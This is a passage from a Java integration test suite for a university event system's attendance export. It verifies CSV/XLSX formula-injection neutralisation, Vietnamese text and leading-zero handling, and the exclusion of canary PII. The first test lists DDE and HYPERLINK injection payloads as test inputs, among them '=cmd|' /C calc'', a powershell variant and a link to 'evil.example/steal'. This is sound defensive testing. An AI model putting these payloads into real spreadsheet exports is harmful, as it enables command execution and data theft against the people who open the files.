package vn.edu.qnu.events.importer.export;

import com.jayway.jsonpath.JsonPath;
import org.apache.commons.csv.CSVRecord;
import org.apache.poi.ss.usermodel.Cell;
import org.apache.poi.ss.usermodel.CellType;
import org.apache.poi.ss.usermodel.DataFormatter;
import org.apache.poi.ss.usermodel.Row;
import org.apache.poi.ss.usermodel.Sheet;
import org.apache.poi.xssf.usermodel.XSSFWorkbook;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.boot.webmvc.test.autoconfigure.AutoConfigureMockMvc;
import org.springframework.http.MediaType;
import org.springframework.jdbc.core.simple.JdbcClient;
import org.springframework.mock.web.MockHttpServletResponse;
import org.springframework.mock.web.MockMultipartFile;
import org.springframework.test.context.ActiveProfiles;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;
import vn.edu.qnu.events.auth.AuthSessionRepository;
import vn.edu.qnu.events.auth.JwtService;
import vn.edu.qnu.events.event.AttendanceMethod;
import vn.edu.qnu.events.event.Event;
import vn.edu.qnu.events.event.EventRepository;
import vn.edu.qnu.events.event.EventStatus;
import vn.edu.qnu.events.evidence.EvidenceStoragePort;
import vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.MintedSession;
import vn.edu.qnu.events.registration.RegistrationRepository;
import vn.edu.qnu.events.registration.RegistrationStatus;

import java.nio.charset.StandardCharsets;
import java.sql.Timestamp;
import java.text.Normalizer;
import java.time.Instant;
import java.time.LocalDate;
import java.time.temporal.ChronoUnit;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.UUID;
import java.util.concurrent.ThreadLocalRandom;

import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.delete;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.multipart;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.put;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.ADMIN_EXPORT_EVENTS_PATH;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.AUDIT_LOGS_PATH;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.DUMMY_BCRYPT;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.EXPORT_DEPARTMENTS_PATH;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.EXPORT_PATH;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.PARTICIPANTS_PATH;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.XML_FORMULA_TAG_PATTERN;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.assertStandardSecurityHeaders;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.createValidPngBytes;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.decodeUtf8CsvStrippingBom;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.parseCsvRecords;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.parseXlsx;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.readAllXlsxXmlEntries;
import static vn.edu.qnu.events.importer.export.AttendanceExportQaTestSupport.shortTag;

@SpringBootTest
@AutoConfigureMockMvc
@ActiveProfiles("dev")
class EventAttendanceExportQaSecurityAndDataIT {

    private static final String AUTHORIZATION = "Authorization";
    private static final Instant FUTURE_START = Instant.parse("2040-01-02T09:00:00Z");

    @Autowired private MockMvc mockMvc;
    @Autowired private JdbcClient jdbcClient;
    @Autowired private EventRepository eventRepository;
    @Autowired private RegistrationRepository registrationRepository;
    @Autowired private AuthSessionRepository authSessionRepository;
    @Autowired private JwtService jwtService;
    @Autowired private EvidenceStoragePort evidenceStoragePort;

    private AttendanceExportQaTestSupport support;
    private UUID owner01Id;
    private UUID owner02Id;
    private UUID admin01Id;
    private String owner01Token;
    private String admin01Token;

    @BeforeEach
    void setUp() {
        support = new AttendanceExportQaTestSupport(
                jdbcClient, eventRepository, registrationRepository, authSessionRepository, jwtService, evidenceStoragePort
        );
        owner01Id = support.userId("owner01");
        owner02Id = support.userId("owner02");
        admin01Id = support.userId("admin01");
        owner01Token = support.mintToken(owner01Id, List.of("EVENT_OWNER"), null).token();
        admin01Token = support.mintToken(admin01Id, List.of("SYSTEM_ADMIN"), null).token();
    }

    @AfterEach
    void tearDown() {
        support.cleanup();
    }

    @Test
    @DisplayName("QE-63 QA IT 1: Chống Formula Injection toàn diện (=cmd|, DDE, HYPERLINK, NBSP, zero-width, ISO control) trên CSV, XLSX & XML gốc")
    void neutralizesFormulaInjectionMatrixAcrossCsvXlsxAndRawXml() throws Exception {
        String tag = shortTag();
        String rawDeptName = "\u200B@Khoa Công nghệ thông tin";
        String rawClassCode = "=C" + tag;
        String rawClassName = "\t+Lớp CNTT, \"K49\"";
        String rawTitle = "=cmd|' /C calc'!A0 — Hội thảo, \"QNU\"";
        String rawActivityType = "\u00A0-Hội thảo";

        UUID deptId = support.createDepartment("D_" + tag, rawDeptName);
        UUID classId = support.createClass(rawClassCode, rawClassName, "Khoa CNTT", deptId);
        Event event = support.createEvent(
                owner01Id,
                rawTitle,
                rawActivityType,
                EventStatus.PUBLISHED,
                AttendanceMethod.DYNAMIC_QR,
                FUTURE_START,
                FUTURE_START.minus(15, ChronoUnit.MINUTES),
                FUTURE_START,
                null,
                100,
                5,
                Set.of(classId),
                null,
                null,
                null
        );

        record FormulaCase(String code, String name, boolean expectCodePrefixed, boolean expectNamePrefixed) {
            String expectedXlsxName() {
                String expected = expectNamePrefixed ? "'" + name : name;
                StringBuilder normalized = new StringBuilder(expected.length());
                for (int i = 0; i < expected.length(); i++) {
                    char ch = expected.charAt(i);
                    // XML 1.0 forbids ISO control chars below 0x20 except \t, \r, \n; SXSSFWorkbook writes them as '?'
                    if (ch < 0x20 && ch != '\t' && ch != '\r' && ch != '\n') {
                        normalized.append('?');
                    } else {
                        normalized.append(ch);
                    }
                }
                return normalized.toString();
            }
        }

        List<FormulaCase> cases = List.of(
                new FormulaCase("0046" + tag + "01", "=cmd|' /C calc'!A0", false, true),
                new FormulaCase("0046" + tag + "02", "=cmd|'/C powershell -c calc'!_xlbgnm.A1", false, true),
                new FormulaCase("0046" + tag + "03", "=HYPERLINK(\"https://evil.example/steal\",\"Click\")", false, true),
                new FormulaCase("0046" + tag + "04", "+1+1", false, true),
                new FormulaCase("0046" + tag + "05", "-2+3", false, true),
                new FormulaCase("0046" + tag + "06", "@SUM(1+1)*cmd|' /C calc'!A0", false, true),
                new FormulaCase("0046" + tag + "07", "\t=cmd|' /C calc'!A0", false, true),
                new FormulaCase("0046" + tag + "08", "\r=1+1", false, true),
                new FormulaCase("0046" + tag + "09", "\n=1+1", false, true),
                new FormulaCase("0046" + tag + "10", "   =cmd|' /C calc'!A0", false, true),
                new FormulaCase("0046" + tag + "11", "\u00A0=cmd|' /C calc'!A0", false, true),
                new FormulaCase("0046" + tag + "12", "\u200B=cmd|' /C calc'!A0", false, true),
                new FormulaCase("0046" + tag + "13", "\u200C+1+1", false, true),
                new FormulaCase("0046" + tag + "14", "\u200D-2+3", false, true),
                new FormulaCase("0046" + tag + "15", "\u2060@SUM(1,2)", false, true),
                new FormulaCase("0046" + tag + "16", "\uFEFF=cmd|' /C calc'!A0", false, true),
                new FormulaCase("0046" + tag + "17", "\u0001=cmd|' /C calc'!A0", false, true),
                new FormulaCase("0046" + tag + "18", "\u0008+1", false, true),
                new FormulaCase("0046" + tag + "19", "\u000B=1+1", false, true),
                new FormulaCase("0046" + tag + "20", "\f=1+1", false, true),
                new FormulaCase("0046" + tag + "21", "=cmd|\"a,b\"!A0\nline2", false, true),
                new FormulaCase("=001_" + tag, "Nguyễn Văn Bình", true, false),
                new FormulaCase("+002_" + tag, "'AlreadyEscaped", true, false),
                new FormulaCase("004651" + tag.substring(0, 4), "\u200BAn toàn không trigger", false, false)
        );

        Instant regBase = FUTURE_START.minus(3, ChronoUnit.HOURS);
        for (int i = 0; i < cases.size(); i++) {
            FormulaCase c = cases.get(i);
            UUID studentId = support.createStudent("qa_f_" + tag + "_" + i, c.code(), c.name(), classId);
            support.insertRegistration(event.getId(), studentId, RegistrationStatus.REGISTERED,
                    regBase.plus(i, ChronoUnit.SECONDS), null);
            support.insertAttendance(event.getId(), studentId, "DYNAMIC_QR", "ACCEPTED",
                    FUTURE_START.plus(i, ChronoUnit.SECONDS), null, null, null, null, null);
        }

        // 1. Kiểm chứng CSV (BOM UTF-8 + RFC4180 15 cột + tiền tố ' cho mọi ô nguy hiểm)
        MockHttpServletResponse csvResp = performExport(event.getId(), owner01Token, Map.of("format", "csv"));
        assertStandardSecurityHeaders(csvResp);
        assertThat(csvResp.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT))
                .isEqualTo(String.valueOf(cases.size()));

        List<CSVRecord> csvRecords = parseCsvRecords(csvResp.getContentAsByteArray());
        assertThat(csvRecords).hasSize(cases.size() + 1);
        assertThat(csvRecords.get(0).toList()).containsExactlyElementsOf(EventAttendanceExportWriter.HEADERS);

        Map<String, CSVRecord> csvByCode = new LinkedHashMap<>();
        for (int r = 1; r < csvRecords.size(); r++) {
            CSVRecord rec = csvRecords.get(r);
            assertThat(rec.size()).isEqualTo(15);
            csvByCode.put(rec.get(4), rec);
        }

        for (FormulaCase c : cases) {
            String expectedCode = c.expectCodePrefixed() ? "'" + c.code() : c.code();
            String expectedName = c.expectNamePrefixed() ? "'" + c.name() : c.name();
            CSVRecord rec = csvByCode.get(expectedCode);
            assertThat(rec).as("CSV row for code %s", expectedCode).isNotNull();
            assertThat(rec.get(2)).isEqualTo("'" + rawTitle);
            assertThat(rec.get(3)).isEqualTo("'" + rawActivityType);
            assertThat(rec.get(4)).isEqualTo(expectedCode);
            assertThat(rec.get(5)).isEqualTo(expectedName);
            assertThat(rec.get(6)).isEqualTo("'" + rawClassCode);
            assertThat(rec.get(7)).isEqualTo("'" + rawClassName);
            assertThat(rec.get(8)).isEqualTo("'" + rawDeptName);
        }

        // 2. Kiểm chứng XLSX (0 ô CellType.FORMULA, style '@', và 0 thẻ <f> trong XML gốc của ZIP)
        MockHttpServletResponse xlsxResp = performExport(event.getId(), owner01Token, Map.of("format", "xlsx"));
        assertStandardSecurityHeaders(xlsxResp);
        assertThat(xlsxResp.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT))
                .isEqualTo(String.valueOf(cases.size()));
        byte[] xlsxBytes = xlsxResp.getContentAsByteArray();

        try (XSSFWorkbook wb = parseXlsx(xlsxBytes)) {
            Sheet sheet = wb.getSheet("Attendance");
            assertThat(sheet).isNotNull();
            assertThat(sheet.getLastRowNum()).isEqualTo(cases.size());

            Map<String, Row> xlsxByCode = new LinkedHashMap<>();
            for (int r = 1; r <= sheet.getLastRowNum(); r++) {
                Row row = sheet.getRow(r);
                for (int col = 0; col < 15; col++) {
                    Cell cell = row.getCell(col);
                    assertThat(cell.getCellType()).isNotEqualTo(CellType.FORMULA);
                    if (col >= 1 && col <= 13) {
                        assertThat(cell.getCellType()).isEqualTo(CellType.STRING);
                        assertThat(cell.getCellStyle().getDataFormatString()).isEqualTo("@");
                    }
                }
                xlsxByCode.put(row.getCell(4).getStringCellValue(), row);
            }

            for (FormulaCase c : cases) {
                String expectedCode = c.expectCodePrefixed() ? "'" + c.code() : c.code();
                String expectedName = c.expectNamePrefixed() ? "'" + c.name() : c.name();
                Row row = xlsxByCode.get(expectedCode);
                assertThat(row).as("XLSX row for code %s", expectedCode).isNotNull();
                assertThat(row.getCell(2).getStringCellValue()).isEqualTo("'" + rawTitle);
                assertThat(row.getCell(3).getStringCellValue()).isEqualTo("'" + rawActivityType);
                assertThat(row.getCell(4).getStringCellValue()).isEqualTo(expectedCode);
                assertThat(row.getCell(5).getStringCellValue()).isEqualTo(c.expectedXlsxName());
                if (c.expectNamePrefixed()) {
                    assertThat(row.getCell(5).getStringCellValue()).startsWith("'");
                }
                assertThat(row.getCell(6).getStringCellValue()).isEqualTo("'" + rawClassCode);
                assertThat(row.getCell(7).getStringCellValue()).isEqualTo("'" + rawClassName);
                assertThat(row.getCell(8).getStringCellValue()).isEqualTo("'" + rawDeptName);
            }
        }

        Map<String, String> xmlEntries = readAllXlsxXmlEntries(xlsxBytes);
        assertThat(xmlEntries).containsKey("xl/worksheets/sheet1.xml");
        for (Map.Entry<String, String> entry : xmlEntries.entrySet()) {
            assertThat(XML_FORMULA_TAG_PATTERN.matcher(entry.getValue()).find())
                    .as("No <f> formula tag allowed in %s", entry.getKey())
                    .isFalse();
        }
    }

    @Test
    @DisplayName("QE-63 QA IT 2: Toàn vẹn tiếng Việt UTF-8 (NFC/NFD), giờ GMT+7, bảo toàn số 0 đầu (gồm 18 chữ số) và lọc q tiếng Việt")
    void preservesFullVietnameseUtf8AndLeadingZerosAcrossCsvAndXlsx() throws Exception {
        String tag = shortTag();
        String num4 = String.valueOf(ThreadLocalRandom.current().nextInt(1000, 9999));

        String deptName = "Khoa Công nghệ thông tin — ĐH Quy Nhơn";
        String classCode1 = "0049" + tag;
        String className1 = "CNTT K49 — \"Chất lượng cao\"";
        String classCode2 = "0001" + tag;
        String className2 = "Lớp 0001 — Đổi mới & Sáng tạo";
        String eventTitle = "Hội thảo Tiếng Việt, Đổi mới & Sáng tạo — ĐH Quy Nhơn (ĂÂĐÊÔƠƯ)";

        UUID deptId = support.createDepartment("VN_" + tag, deptName);
        UUID class1 = support.createClass(classCode1, className1, "Khoa CNTT", deptId);
        UUID class2 = support.createClass(classCode2, className2, "Khoa CNTT", deptId);

        Event event = support.createEvent(
                owner01Id,
                eventTitle,
                "Hội thảo khoa học",
                EventStatus.PUBLISHED,
                AttendanceMethod.DYNAMIC_QR,
                FUTURE_START,
                FUTURE_START.minus(15, ChronoUnit.MINUTES),
                FUTURE_START,
                null,
                100,
                5,
                Set.of(class1, class2),
                null,
                null,
                null
        );

        String codeThao = "00" + num4 + "0001";
        String codeDat = "0000" + num4 + "56";
        String codeNhu = "0000000000" + num4;
        String codeLoc18 = "0123456789" + num4 + "4567"; // 18 chữ số bắt đầu bằng 0
        String codeDuong = "004651" + num4;

        String nameThao = "Nguyễn Thị Phương Thảo";
        String nameDat = "Đặng Đức Đạt — Ă Â Đ Ê Ô Ơ Ư ă â đ ê ô ơ ư";
        String nameNhu = "Phạm Quỳnh Như (àáảãạ ằắẳẵặ ềếểễệ ờớởỡợ ừứửữự ỳýỷỹỵ)";
        String nameLocNfd = Normalizer.normalize("Hồ Tấn Lộc — Dạng NFD", Normalizer.Form.NFD);
        String nameDuong = "Bùi Hoàng Ánh Dương, \"K49\"";

        record StudentSample(String code, String name, UUID classId, String expectedClassCode, String expectedClassName) {
        }
        List<StudentSample> samples = List.of(
                new StudentSample(codeThao, nameThao, class1, classCode1, className1),
                new StudentSample(codeDat, nameDat, class1, classCode1, className1),
                new StudentSample(codeNhu, nameNhu, class2, classCode2, className2),
                new StudentSample(codeLoc18, nameLocNfd, class2, classCode2, className2),
                new StudentSample(codeDuong, nameDuong, class1, classCode1, className1)
        );

        Instant regAtUtc = Instant.parse("2040-01-02T02:05:09Z"); // 2040-01-02 09:05:09 GMT+7
        Instant attAtUtc = Instant.parse("2040-01-02T09:15:30Z"); // 2040-01-02 16:15:30 GMT+7

        for (int i = 0; i < samples.size(); i++) {
            StudentSample s = samples.get(i);
            UUID stuId = support.createStudent("qa_vn_" + tag + "_" + i, s.code(), s.name(), s.classId());
            support.insertRegistration(event.getId(), stuId, RegistrationStatus.REGISTERED, regAtUtc, null);
            support.insertAttendance(event.getId(), stuId, "DYNAMIC_QR", "ACCEPTED", attAtUtc,
                    null, null, null, null, null);
        }

        // 1. Kiểm chứng CSV (BOM, strict UTF-8, NFC & NFD, GMT+7, số 0 đầu)
        MockHttpServletResponse csvResp = performExport(event.getId(), owner01Token, Map.of("format", "csv"));
        assertThat(csvResp.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT)).isEqualTo("5");
        List<CSVRecord> csvRecords = parseCsvRecords(csvResp.getContentAsByteArray());
        assertThat(csvRecords).hasSize(6);

        Map<String, CSVRecord> csvByCode = new LinkedHashMap<>();
        for (int r = 1; r < csvRecords.size(); r++) {
            CSVRecord rec = csvRecords.get(r);
            csvByCode.put(rec.get(4), rec);
        }
        for (StudentSample s : samples) {
            CSVRecord rec = csvByCode.get(s.code());
            assertThat(rec).isNotNull();
            assertThat(rec.get(2)).isEqualTo(eventTitle);
            assertThat(rec.get(4)).isEqualTo(s.code());
            assertThat(rec.get(5)).isEqualTo(s.name());
            assertThat(rec.get(6)).isEqualTo(s.expectedClassCode());
            assertThat(rec.get(7)).isEqualTo(s.expectedClassName());
            assertThat(rec.get(8)).isEqualTo(deptName);
            assertThat(rec.get(10)).isEqualTo("2040-01-02 09:05:09");
            assertThat(rec.get(13)).isEqualTo("2040-01-02 16:15:30");
            assertThat(rec.get(14)).isEqualTo("5");
        }

        // 2. Kiểm chứng XLSX (CellType.STRING, style '@', DataFormatter giữ nguyên số 0 đầu & tiếng Việt)
        MockHttpServletResponse xlsxResp = performExport(event.getId(), owner01Token, Map.of("format", "xlsx"));
        DataFormatter formatter = new DataFormatter();
        try (XSSFWorkbook wb = parseXlsx(xlsxResp.getContentAsByteArray())) {
            Sheet sheet = wb.getSheet("Attendance");
            assertThat(sheet.getLastRowNum()).isEqualTo(5);

            Map<String, Row> xlsxByCode = new LinkedHashMap<>();
            for (int r = 1; r <= sheet.getLastRowNum(); r++) {
                Row row = sheet.getRow(r);
                xlsxByCode.put(formatter.formatCellValue(row.getCell(4)), row);
            }
            for (StudentSample s : samples) {
                Row row = xlsxByCode.get(s.code());
                assertThat(row).as("XLSX row for MSSV %s", s.code()).isNotNull();
                Cell codeCell = row.getCell(4);
                Cell classCodeCell = row.getCell(6);
                assertThat(codeCell.getCellType()).isEqualTo(CellType.STRING);
                assertThat(codeCell.getCellStyle().getDataFormatString()).isEqualTo("@");
                assertThat(formatter.formatCellValue(codeCell)).isEqualTo(s.code());
                assertThat(classCodeCell.getCellType()).isEqualTo(CellType.STRING);
                assertThat(classCodeCell.getCellStyle().getDataFormatString()).isEqualTo("@");
                assertThat(formatter.formatCellValue(classCodeCell)).isEqualTo(s.expectedClassCode());
                assertThat(row.getCell(5).getStringCellValue()).isEqualTo(s.name());
                assertThat(row.getCell(10).getStringCellValue()).isEqualTo("2040-01-02 09:05:09");
                assertThat(row.getCell(13).getStringCellValue()).isEqualTo("2040-01-02 16:15:30");
            }
        }

        // 3. Kiểm chứng lọc q theo tiếng Việt (đặng, phương thảo) & tiền tố số 0 đầu (0000000000)
        MockHttpServletResponse qDatResp = performExport(event.getId(), owner01Token,
                Map.of("format", "csv", "q", "đặng"));
        assertThat(qDatResp.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT)).isEqualTo("1");
        assertThat(parseCsvRecords(qDatResp.getContentAsByteArray()).get(1).get(4)).isEqualTo(codeDat);

        MockHttpServletResponse qThaoResp = performExport(event.getId(), owner01Token,
                Map.of("format", "csv", "q", "phương thảo"));
        assertThat(qThaoResp.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT)).isEqualTo("1");
        assertThat(parseCsvRecords(qThaoResp.getContentAsByteArray()).get(1).get(4)).isEqualTo(codeThao);

        MockHttpServletResponse qZeroResp = performExport(event.getId(), owner01Token,
                Map.of("format", "xlsx", "q", "0000000000"));
        assertThat(qZeroResp.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT)).isEqualTo("1");
        try (XSSFWorkbook wb = parseXlsx(qZeroResp.getContentAsByteArray())) {
            assertThat(wb.getSheet("Attendance").getRow(1).getCell(4).getStringCellValue()).isEqualTo(codeNhu);
        }
    }

    @Test
    @DisplayName("QE-63 QA IT 3: Luồng QE-34 Evidence thật & bảo đảm không chứa URL Evidence, storageKey hay PII trong CSV/XLSX/XML")
    void excludesLiveQe34EvidenceUrlsAndAllSensitivePiiAcrossCsvXlsxAndRawXml() throws Exception {
        String tag = shortTag();
        String bannerUrlCanary = "https://cdn.qnu.edu.vn/secret-banner-canary-" + tag + ".jpg";
        String secretLoginEmail = "qnu_secret_login_" + tag + "@st.qnu.edu.vn";
        String secretGoogleSub = "google-sub-canary-" + tag;
        String secretPersonalEmail = "personal_canary_" + tag + "@gmail.com";
        String secretIdCard = "052204009876";
        String secretApproveNote = "SECRET_APPROVE_NOTE_" + tag;
        String secretRejectReason = "SECRET_BCS_REJECT_NOTE_" + tag;
        String secretGpsReason = "SECRET_GPS_SPOOF_" + tag;
        String secretUrlStorageKey = "https://s3.internal.qnu.edu.vn/private/evidence-url-canary-" + tag + ".png";
        String secretAttemptBody = "SECRET_ATTEMPT_BODY_" + tag;
        String secretAppealReason = "SECRET_APPEAL_REASON_" + tag;
        String secretAppealAttachmentUrl = "https://private.qnu.edu.vn/appeals/secret-att-" + tag + ".jpg";
        String secretAppealDecision = "SECRET_APPEAL_DECISION_" + tag;

        UUID deptId = support.createDepartment("EV_" + tag, "Khoa Minh Chứng " + tag);
        UUID classId = support.createClass("CEV_" + tag, "Lớp Minh Chứng " + tag, "Khoa Minh Chứng", deptId);

        Instant now = Instant.now();
        Event event = support.createEvent(
                owner01Id,
                "Sự kiện Minh Chứng QE-34 & QE-63 " + tag,
                "Hội thảo khoa học",
                EventStatus.PUBLISHED,
                AttendanceMethod.EVIDENCE,
                now.minus(5, ChronoUnit.MINUTES),
                now.minus(10, ChronoUnit.MINUTES),
                now.plus(30, ChronoUnit.MINUTES),
                now.plus(2, ChronoUnit.HOURS),
                100,
                5,
                Set.of(classId),
                bannerUrlCanary,
                13.758901,
                109.218301
        );

        UUID bcsId = support.createUser("qa_bcs_" + tag, List.of("STUDENT", "CLASS_REPRESENTATIVE"),
                "Ban Cán Sự " + tag, "0046590001_" + tag, classId, null, null);
        support.assignBcs(bcsId, classId, admin01Id);
        String bcsToken = support.mintToken(bcsId, List.of("STUDENT", "CLASS_REPRESENTATIVE"), classId).token();

        String selfCode = "004651" + tag + "1";
        String proxyTargetCode = "004651" + tag + "2";
        String proxySubmitterCode = "004651" + tag + "3";

        UUID svSelf = support.createUser("qa_ev_self_" + tag, List.of("STUDENT"), "Sinh Viên Tự Nộp",
                selfCode, classId, secretLoginEmail, secretGoogleSub);
        support.insertStudentProfile(svSelf, secretPersonalEmail, secretIdCard, LocalDate.of(2005, 8, 19), "Nữ");

        UUID svProxyTarget = support.createStudent("qa_ev_tgt_" + tag, proxyTargetCode, "Sinh Viên Được Nộp Hộ", classId);
        UUID svProxySubmitter = support.createStudent("qa_ev_sub_" + tag, proxySubmitterCode, "Sinh Viên Nộp Hộ", classId);

        support.insertRegistration(event.getId(), svSelf, RegistrationStatus.REGISTERED, now.minus(1, ChronoUnit.HOURS), null);
        support.insertRegistration(event.getId(), svProxyTarget, RegistrationStatus.REGISTERED, now.minus(55, ChronoUnit.MINUTES), null);
        support.insertRegistration(event.getId(), svProxySubmitter, RegistrationStatus.REGISTERED, now.minus(50, ChronoUnit.MINUTES), null);

        String selfToken = support.mintToken(svSelf, List.of("STUDENT"), classId).token();
        String proxySubmitterToken = support.mintToken(svProxySubmitter, List.of("STUDENT"), classId).token();

        byte[] pngBytes = createValidPngBytes();
        MvcResult selfUploadRes = mockMvc.perform(multipart("/api/v1/events/{id}/attendance/evidence", event.getId())
                        .file(new MockMultipartFile("file", "self-evidence.png", "image/png", pngBytes))
                        .header(AUTHORIZATION, "Bearer " + selfToken)
                        .header("Idempotency-Key", "qa-ev-self-" + tag))
                .andExpect(status().isCreated())
                .andExpect(jsonPath("$.status").value("PENDING"))
                .andReturn();
        UUID selfEvidenceId = UUID.fromString(
                JsonPath.read(selfUploadRes.getResponse().getContentAsString(), "$.evidenceId"));
        String selfStorageKey = jdbcClient.sql("SELECT storage_key FROM attendance_evidences WHERE id = :id")
                .param("id", selfEvidenceId)
                .query(String.class)
                .single();
        support.trackStorageKey(selfStorageKey);

        MvcResult proxyUploadRes = mockMvc.perform(multipart("/api/v1/events/{id}/attendance/proxy", event.getId())
                        .file(new MockMultipartFile("file", "proxy-evidence.png", "image/png", pngBytes))
                        .param("studentCode", proxyTargetCode)
                        .header(AUTHORIZATION, "Bearer " + proxySubmitterToken)
                        .header("Idempotency-Key", "qa-ev-proxy-" + tag))
                .andExpect(status().isCreated())
                .andExpect(jsonPath("$.status").value("PENDING"))
                .andReturn();
        String proxyJson = proxyUploadRes.getResponse().getContentAsString();
        UUID proxyEvidenceId = UUID.fromString(JsonPath.read(proxyJson, "$.evidenceId"));
        UUID proxyAttendanceId = UUID.fromString(JsonPath.read(proxyJson, "$.attendanceId"));
        String proxyStorageKey = jdbcClient.sql("SELECT storage_key FROM attendance_evidences WHERE id = :id")
                .param("id", proxyEvidenceId)
                .query(String.class)
                .single();
        support.trackStorageKey(proxyStorageKey);

        // Xác nhận endpoint xem file minh chứng QE-34 hoạt động với BCS nhưng bị chặn 403 với SYSTEM_ADMIN
        mockMvc.perform(get("/api/v1/review/evidences/{id}/file", selfEvidenceId)
                        .header(AUTHORIZATION, "Bearer " + bcsToken))
                .andExpect(status().isOk());
        mockMvc.perform(get("/api/v1/review/evidences/{id}/file", selfEvidenceId)
                        .header(AUTHORIZATION, "Bearer " + admin01Token))
                .andExpect(status().isForbidden());

        // BCS duyệt minh chứng tự nộp và từ chối minh chứng nộp hộ kèm lý do canary
        mockMvc.perform(post("/api/v1/review/evidences/{id}/approve", selfEvidenceId)
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"note\":\"" + secretApproveNote + "\"}")
                        .header(AUTHORIZATION, "Bearer " + bcsToken))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.status").value("ACCEPTED"));

        mockMvc.perform(post("/api/v1/review/evidences/{id}/reject", proxyEvidenceId)
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"reason\":\"" + secretRejectReason + "\"}")
                        .header(AUTHORIZATION, "Bearer " + bcsToken))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.status").value("REJECTED"));

        // Gắn thêm canary URL storage_key, GPS nghi vấn, response_body và appeals attachments/notes
        UUID gpsAttId = support.insertAttendance(event.getId(), svProxySubmitter, "GPS", "ACCEPTED",
                now.minus(1, ChronoUnit.MINUTES), 13.776655, 109.224433, 12.5, 42.3, secretGpsReason);
        UUID canaryEvidenceId = support.insertEvidenceRow(gpsAttId, event.getId(), svProxySubmitter, svProxySubmitter,
                false, secretUrlStorageKey, "image/png", 2048, secretRejectReason);
        support.insertAttemptRow(event.getId(), svProxySubmitter, "GPS", "qa-attempt-" + tag,
                "{\"payload\":\"" + secretAttemptBody + "\"}");
        support.insertAppealRow(event.getId(), svProxyTarget, proxyAttendanceId, secretAppealReason,
                "[{\"url\":\"" + secretAppealAttachmentUrl + "\"}]", secretAppealDecision);

        List<String> forbiddenCanaries = List.of(
                "/review/evidences/",
                "/evidences/",
                selfEvidenceId.toString(),
                proxyEvidenceId.toString(),
                canaryEvidenceId.toString(),
                selfStorageKey,
                proxyStorageKey,
                secretUrlStorageKey,
                bannerUrlCanary,
                secretLoginEmail,
                secretGoogleSub,
                secretPersonalEmail,
                secretIdCard,
                "2005-08-19",
                "13.758901",
                "109.218301",
                "13.776655",
                "109.224433",
                secretApproveNote,
                secretRejectReason,
                secretGpsReason,
                secretAttemptBody,
                secretAppealReason,
                secretAppealAttachmentUrl,
                secretAppealDecision,
                DUMMY_BCRYPT
        );

        for (String callerToken : List.of(owner01Token, admin01Token)) {
            MockHttpServletResponse csvResp = performExport(event.getId(), callerToken, Map.of("format", "csv"));
            assertStandardSecurityHeaders(csvResp);
            assertThat(csvResp.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT)).isEqualTo("3");
            String csvRaw = decodeUtf8CsvStrippingBom(csvResp.getContentAsByteArray());
            assertDoesNotContainAny(csvRaw, forbiddenCanaries, "CSV export");
            List<CSVRecord> csvRecords = parseCsvRecords(csvResp.getContentAsByteArray());
            assertThat(csvRecords.get(0).toList()).containsExactlyElementsOf(EventAttendanceExportWriter.HEADERS);
            for (String header : csvRecords.get(0)) {
                assertThat(header.toLowerCase())
                        .doesNotContain("evidence")
                        .doesNotContain("url")
                        .doesNotContain("email")
                        .doesNotContain("cccd")
                        .doesNotContain("gps")
                        .doesNotContain("storage")
                        .doesNotContain("password");
            }

            MockHttpServletResponse xlsxResp = performExport(event.getId(), callerToken, Map.of("format", "xlsx"));
            assertStandardSecurityHeaders(xlsxResp);
            assertThat(xlsxResp.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT)).isEqualTo("3");
            byte[] xlsxBytes = xlsxResp.getContentAsByteArray();

            StringBuilder xlsxCellsText = new StringBuilder();
            try (XSSFWorkbook wb = parseXlsx(xlsxBytes)) {
                Sheet sheet = wb.getSheet("Attendance");
                assertThat(sheet.getLastRowNum()).isEqualTo(3);
                for (Row row : sheet) {
                    for (Cell cell : row) {
                        assertThat(cell.getCellType()).isNotEqualTo(CellType.FORMULA);
                        if (cell.getCellType() == CellType.STRING) {
                            xlsxCellsText.append(cell.getStringCellValue()).append('\n');
                        }
                    }
                }
            }
